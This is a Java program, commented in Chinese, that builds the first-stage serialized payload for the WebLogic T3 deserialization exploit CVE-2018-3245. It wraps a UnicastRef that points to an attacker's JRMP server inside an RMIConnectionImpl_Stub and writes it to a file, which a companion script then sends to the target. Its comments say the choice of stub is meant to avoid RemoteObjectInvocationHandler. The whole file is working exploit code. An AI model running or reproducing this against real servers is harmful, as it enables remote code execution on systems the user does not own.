import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;

import javax.management.remote.rmi.RMIConnectionImpl_Stub;
import java.io.FileOutputStream;
import java.io.ObjectOutputStream;
import java.rmi.server.ObjID;
import java.util.Random;

public class T3Cve20183245PayloadBuilder {
    public static void main(String[] args) throws Exception {
        // 输出文件，后面交给 send_t3.py 作为 T3 消息体发送。
        String output = args.length > 0 ? args[0] : "payload.ser";

        // 攻击者 JRMP 服务地址。这个地址必须能被 WebLogic 服务端访问到。
        String host = args.length > 1 ? args[1] : "127.0.0.1";
        int port = args.length > 2 ? Integer.parseInt(args[2]) : 1099;

        // 1. TCPEndpoint 用来保存 RMI/JRMP 服务端的地址和端口。
        TCPEndpoint endpoint = new TCPEndpoint(host, port);

        // 2. 创建一个远程对象编号 ObjID，并和 TCPEndpoint 一起放入 LiveRef（活跃的远程对象引用）。
        //    每次运行都会生成新的 ObjID，避免 WebLogic JVM 复用已经登记过的远程引用。
        LiveRef liveRef = new LiveRef(new ObjID(new Random().nextInt()), endpoint, false);

        // 3. 把 LiveRef 放进 UnicastRef（可以通过 JRMP 访问的远程引用）。
        UnicastRef unicastRef = new UnicastRef(liveRef);

        // 4. 不再使用 RemoteObjectInvocationHandler，改用 RMIConnectionImpl_Stub 保存远程引用。
        RMIConnectionImpl_Stub stub = new RMIConnectionImpl_Stub(unicastRef);

        // 5. 序列化这个 Stub 对象，生成第一阶段 payload。
        try (ObjectOutputStream objectStream = new ObjectOutputStream(new FileOutputStream(output))) {
            objectStream.writeObject(stub);
        }
    }
}